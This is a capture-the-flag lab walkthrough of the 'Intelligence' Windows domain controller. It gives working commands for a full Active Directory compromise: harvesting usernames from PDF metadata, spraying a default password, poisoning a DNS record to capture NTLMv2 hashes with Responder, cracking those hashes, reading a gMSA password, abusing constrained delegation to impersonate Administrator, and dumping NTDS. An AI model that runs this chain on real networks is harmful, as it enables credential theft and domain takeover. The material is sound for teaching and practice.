# Intelligence Writeup

## Machine Information

| Machine | Intelligence |
|---|---|
| OS | Windows Server 2019 (Build 17763) |
| Difficulty | Medium |
| Target | 10.129.95.154 (`DC.intelligence.htb`) |

> [!Note]
> Intelligence

---

## Enumeration

### Nmap

Nmap showed a Windows Server 2019 Domain Controller for `intelligence.htb` with IIS, Kerberos, LDAP, SMB, and no WinRM exposed. Null SMB authentication worked, but share enumeration and `rpcclient enumdomusers` were denied, and the `guest` account was disabled.

```
PORT      STATE SERVICE           VERSION
53/tcp    open  domain            Simple DNS Plus
80/tcp    open  http              Microsoft IIS httpd 10.0
|_http-title: Intelligence
88/tcp    open  kerberos-sec      Microsoft Windows Kerberos
135/tcp   open  msrpc             Microsoft Windows RPC
139/tcp   open  netbios-ssn       Microsoft Windows netbios-ssn
389/tcp   open  ldap              Microsoft Windows Active Directory LDAP (Domain: intelligence.htb)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http        Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ldapssl?
3268/tcp  open  ldap              Microsoft Windows Active Directory LDAP
9389/tcp  open  mc-nmf            .NET Message Framing
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows
|_clock-skew: 6h58m11s
| smb2-security-mode: 3.1.1: Message signing enabled and required
```

I set `domain=intelligence.htb` and added the DC to `/etc/hosts`. The web root served a static "Intelligence" landing page.

![Intelligence website](./images/website.png)

The Contact page offered two downloadable announcements, `1.pdf` and `2.pdf`, served from `/documents/`.

![Downloadable announcement documents](./images/download_pdf.png)

### Username and Password Discovery from PDFs

The first downloaded PDF was just one page of lorem ipsum text.

![Document URL and body](./images/pdf1.png)

I checked the metadata instead. `exiftool` showed `Creator: William.Lee` for `1.pdf` and `Creator: Jose.Williams` for `2.pdf`, also usernames in `First.Last` format.

```bash
exiftool 1.pdf
exiftool 2.pdf
# Creator : William.Lee
# Creator : Jose.Williams
```

![Creator metadata in exiftool](./images/creator.png)

The `/documents/` directory held many more dated PDFs named `YYYY-MM-DD-upload.pdf`. I generated a date wordlist from 2020-01-01 through 2021-12-31 and used `ffuf` to download every existing PDF with `-od pdfs`, then extracted all `/Creator` values from the raw responses. `strings` could read the `/Creator` metadata because that part is uncompressed, while the body streams were `/FlateDecode` compressed.

```bash
ffuf -w wordlist_upload_dates.txt -u "http://$ip/documents/FUZZ" -ic -v -mc 200 -od pdfs
strings *.pdf | grep -iE "/Creator" > creators.txt
```

![Extracting /Creator metadata](./images/strings.png)

I filtered out `/Creator (TeX)` and stripped the parentheses to get a clean username list.

```bash
grep -vi 'Tex' creators.txt | awk -F '(' '{print $2}' | cut -d ')' -f1 > user.txt
head user.txt
wc -l user.txt
# 99 user.txt
```

![99 parsed usernames](./images/parsing_username.png)

To search the compressed PDF bodies, I installed `pdfgrep` (Poppler-based) and grepped recursively for `password`.

```bash
sudo pacman -S pdfgrep
pdfgrep -i 'password' --recursive
# ./2020-06-04-upload.pdf:Please login using your username and the default password of:
```

![pdfgrep finding the default password reference](./images/pdfgrep.png)

Opening `2020-06-04-upload.pdf` showed a "New Account Guide" giving the default password `NewIntelligenceCorpUser9876`.

![New Account Guide with default password](./images/pdf_2020_6_4.png)

## Initial Foothold

A password spray over LDAP against the 99 extracted usernames returned exactly one valid account, `Tiffany.Molina`.

```bash
nxc ldap $ip -u user.txt -p 'NewIntelligenceCorpUser9876'
# [+] intelligence.htb\Tiffany.Molina:NewIntelligenceCorpUser9876
```

![Valid LDAP login for Tiffany.Molina](./images/nxc_ldap.png)

`Tiffany.Molina` had READ access to `IT`, `Users`, `SYSVOL`, and `NETLOGON`. The `IT` share contained a single file, `downdetector.ps1`.

```bash
nxc smb $ip -u $user -p $pw --shares
smbclient //$ip/IT -U "$user%$pw"
smb: \> get downdetector.ps1
cat downdetector.ps1
```

```powershell
# Check web server status. Scheduled to run every 5min
Import-Module ActiveDirectory
foreach($record in Get-ChildItem "AD:DC=intelligence.htb,CN=MicrosoftDNS,DC=DomainDnsZones,DC=intelligence,DC=htb" | Where-Object Name -like "web*")  {
try {
$request = Invoke-WebRequest -Uri "http://$($record.Name)" -UseDefaultCredentials
if(.StatusCode -ne 200) {
Send-MailMessage -From 'Ted Graves <Ted.Graves@intelligence.htb>' -To 'Ted Graves <Ted.Graves@intelligence.htb>' -Subject "Host: $($record.Name) is down"
}
} catch {}
}
```

The script runs every 5 minutes under `Ted Graves`'s context and iterates over AD DNS records whose name starts with `web*`, issuing an `Invoke-WebRequest` with `-UseDefaultCredentials`. That means I could add a `web*` A record pointing at my own IP and have the DC authenticate to me over HTTP with Ted's credentials.

![IT share listing and downdetector.ps1](./images/powershell_share.png)

I also read `Tiffany.Molina\Desktop\user.txt` from the `Users` share.

```bash
smbclient //$ip/Users -U "$user%$pw"
smb: \Tiffany.Molina\Desktop\> get user.txt
cat user.txt
# 35b730b21761dbd368b68235459a0014
```

![user.txt on Tiffany.Molina's desktop](./images/user_txt.png)

---

## Privilege Escalation

### DNS Poisoning > `Ted.Graves` NetNTLMv2

I added the A record `webrandom.intelligence.htb` > `10.10.15.222` (my VPN IP) using Tiffany's credentials, then verified it showed up in the AD DNS zone. The `-dns-ip $ip` flag is needed so the SOA lookup goes to the DC rather than `127.0.0.53`.

```bash
dnstool.py -u 'intelligence.htb\Tiffany.Molina' -p $pw -dc-ip $ip \
  -a add -r 'webrandom.intelligence.htb' -t A -d 10.10.15.222 -dns-ip $ip intelligence.htb
# [+] LDAP operation completed successfully

bloodyad --host $ip -u $user -p $pw get dnsDump | grep -i web
# recordName: webrandom.intelligence.htb
```

![DNS zone confirming the webrandom record](./images/dnsDump.png)

With `sudo responder -I tun0 -v` listening, the scheduled script hit `http://webrandom.intelligence.htb` and Responder captured an HTTP NTLMv2 challenge-response for `intelligence\Ted.Graves`. Responder also printed an error about binding TCP port 53, which did not affect the HTTP capture.

```bash
sudo responder -I tun0 -v
# [HTTP] NTLMv2 Username : intelligence\Ted.Graves
# [HTTP] NTLMv2 Hash     : Ted.Graves::intelligence:7426a1f491f1ca9d:...
```

![Responder capturing Ted.Graves NTLMv2](./images/responder.png)

Hashcat autodetected mode 5600 (NetNTLMv2) and cracked the hash against rockyou in a few seconds.

```bash
hashcat -a 0 hash.txt /opt/rockyou.txt
# TED.GRAVES::intelligence:...:Mr.Teddy
# Status...........: Cracked
# Hash.Mode........: 5600 (NetNTLMv2)
```

![Hashcat recovering Mr.Teddy](./images/cracked.png)

### From `Ted.Graves` to `svc_int$` gMSA

`Ted.Graves` validated over LDAP and SMB, and `nxc smb -M enum_ca` confirmed AD CS (`intelligence-DC-CA`).

```bash
nxc smb $ip -u Ted.Graves -p 'Mr.Teddy' -M enum_ca
# Active Directory Certificate Services Found.
# http://10.129.95.154/certsrv/certfnsh.asp
```

![enum_ca showing AD CS](./images/enum_ca.png)

I checked the templates with `certipy find`, but only ESC2 target templates showed up nothing directly exploitable.

```bash
certipy find -u "$ted@$domain" -p $hash -dc-ip $ip -target-ip $ip -text
# ESC2 Target Template : Template can be targeted as part of ESC2 exploitation.
#                        This is not a vulnerability by itself.
```

I collected BloodHound data with `bloodyad` instead. The graph showed `Ted.Graves` as a member of `itsupport`, which has `ReadGMSAPassword` on `svc_int$`, and `svc_int$` has `AllowedToDelegate` to `DC.INTELLIGENCE.HTB`.

```bash
bloodyad --host $ip -u $ted -p $hash get bloodhound
```

![BloodHound graph for Ted.Graves, itsupport, and svc_int$](./images/ted_dacl.png)

The same `svc_int$` node also showed outbound enrollment rights on `WORKSTATION`, `IPSECINTERMEDIATEONLINE`, and `MACHINE` certificate templates via `Domain Computers`.

![BloodHound certificate template enrollment edges](./images/svc_int_enroll.png)

I confirmed the delegation attributes directly with `bloodyad get object`.

```bash
bloodyad --host $ip -u $ted -p $hash get object 'svc_int$' \
  --attr sAMAccountName,distinguishedName,userAccountControl,msDS-AllowedToDelegateTo,dNSHostName
```

```text
distinguishedName: CN=svc_int,CN=Managed Service Accounts,DC=intelligence,DC=htb
dNSHostName: svc_int.intelligence.htb
msDS-AllowedToDelegateTo: WWW/dc.intelligence.htb
sAMAccountName: svc_int$
userAccountControl: WORKSTATION_TRUST_ACCOUNT; TRUSTED_TO_AUTH_FOR_DELEGATION
```

![svc_int$ delegation attributes](./images/get_attr.png)

Because `itsupport` can read the gMSA password, `nxc ldap --gmsa` returned the `svc_int$` NTLM hash and AES keys, along with `PrincipalsAllowedToReadPassword: ['DC$', 'itsupport']`.

```bash
nxc ldap $ip -u $ted -p $hash --gmsa
# Account: svc_int$   NTLM: bf23b00385a7e87008cd1ba9520fbf8a
#   PrincipalsAllowedToReadPassword: ['DC$', 'itsupport']
#   aes256-cts-hmac-sha1-96: d4bfb96d2b9ea834365af32a3eb43fdc1e0d739bf9e1ce42598603101c3c4adf
```

![GMSA credentials for svc_int$](./images/gmsa.png)

BloodHound's DACL view on `DC.INTELLIGENCE.HTB` also showed the `ReadGMSAPassword` edge from `DC$` toward `svc_int$`, plus `GetChanges` / `GetChangesAll` rights for `Enterprise Domain Controllers`.

![BloodHound DACL on the DC computer object](./images/dc_dacl.png)

### Constrained Delegation to Administrator

Using the gMSA AES256 key, I requested a TGT for `svc_int$`, then an S4U2Proxy service ticket impersonating `Administrator` for `WWW/dc.intelligence.htb`, swapped the service name to `HOST/DC@INTELLIGENCE.HTB` with `-altservice HOST/DC/intelligence`, and saved `Administrator@HOST_DC@INTELLIGENCE.HTB.ccache`. (i dun't thimk TGT.py is needed here but i usually do, nvm lah)

```bash
getTGT.py $domain/svc_int$ -dc-ip $ip \
  -aesKey 'd4bfb96d2b9ea834365af32a3eb43fdc1e0d739bf9e1ce42598603101c3c4adf'
# [*] Saving ticket in svc_int$.ccache

getST.py $domain/svc_int$ \
  -aesKey 'd4bfb96d2b9ea834365af32a3eb43fdc1e0d739bf9e1ce42598603101c3c4adf' \
  -spn WWW/dc.intelligence.htb -altservice HOST/DC/intelligence \
  -impersonate Administrator -dc-ip $ip
# [*] Requesting S4U2self
# [*] Requesting S4U2Proxy
# [*] Changing service from WWW/dc.intelligence.htb@INTELLIGENCE.HTB to HOST/DC@INTELLIGENCE.HTB
# [*] Saving ticket in Administrator@HOST_DC@INTELLIGENCE.HTB.ccache
```

![getST](./images/GetST.png)

With `KRB5CCNAME` pointing at that ccache, `nxc smb -k --use-kcache --ntds` authenticated as `Administrator` and dumped the NTDS hashes, including the Administrator NT hash `9075113fe16cf74f7c0f9b27e882dad3`.

```bash
export KRB5CCNAME=Administrator@HOST_DC@INTELLIGENCE.HTB.ccache
nxc smb $domain -k --use-kcache --ntds
# [+] intelligence.htb\Administrator from ccache (Pwn3d!)
# Administrator:500:aad3b435b51404eeaad3b435b51404ee:9075113fe16cf74f7c0f9b27e882dad3:::
```

![NTDS dump showing the Administrator hash](./images/ntds.png)

## Root

```bash
evil-winrm-py -i $ip -u Administrator -H '9075113fe16cf74f7c0f9b27e882dad3'
type ../DEsktop\root.txt
# edc3046ec62e8e7302be0e6100730811
```

![Root flag captured](./images/root.png)

---

## Lessons Learned

- **PDF metadata can be a user list.** `/Creator` in the public announcement PDFs gave `First.Last` usernames, and generating a date wordlist for `/documents/YYYY-MM-DD-upload.pdf` uncovered 99 PDFs and 99 usernames.
- **Use a PDF parser for compressed streams.** `strings` only sees uncompressed metadata; `pdfgrep` (Poppler) read the `/FlateDecode` body of `2020-06-04-upload.pdf` and found the default password.
- **`-UseDefaultCredentials` in a scheduled script is an authentication primitive.** Poisoning a `web*` DNS A record to my IP made the DC send `Ted.Graves`'s NetNTLMv2 hash to Responder over HTTP.
- **Readable gMSA passwords plus constrained delegation is domain admin.** `itsupport` could read `svc_int$`'s AES key; `svc_int$` could delegate to `WWW/dc.intelligence.htb`, and `-altservice` converted that into a `HOST/DC` service ticket impersonating Administrator.

---

## Tools & References

| Tool | Purpose |
|---|---|
| nmap | Port/service discovery, clock skew check |
| nxc | Null/guest SMB checks, LDAP password spray, share listing, ADCS/GMSA/NTDS modules |
| exiftool | PDF `/Creator` metadata inspection |
| ffuf | Date-based fuzzing of `/documents/` to download PDFs |
| strings, grep, awk, cut | Extracting usernames from `/Creator` metadata |
| pdfgrep | Searching compressed PDF body text for the default password |
| smbclient.py / smbclient | Reading `IT` and `Users` shares |
| dnstool.py, bloodyad | Adding the `webrandom` DNS A record, DNS dump, BloodHound collection, object attributes |
| Responder | Capturing `Ted.Graves` NetNTLMv2 over HTTP |
| hashcat | Cracking NetNTLMv2 (mode 5600) with rockyou |
| certipy | AD CS template enumeration |
| getTGT.py, getST.py | gMSA TGT and S4U2Proxy ticket to `HOST/DC` as Administrator |
| evil-winrm-py | WinRM shell as Administrator to read `root.txt` |

**References:**
- [Impacket getST.py](https://github.com/fortra/impacket/blob/master/examples/getST.py)
- [BloodHound Constrained Delegation](https://bloodhound.specterops.io/resources/attack-paths)
- [Certipy (ly4k)](https://github.com/ly4k/Certipy)
- [pdfgrep](https://pdfgrep.org/)
- [dnstool.py](https://github.com/dirkjanm/krbrelayx/blob/master/dnstool.py)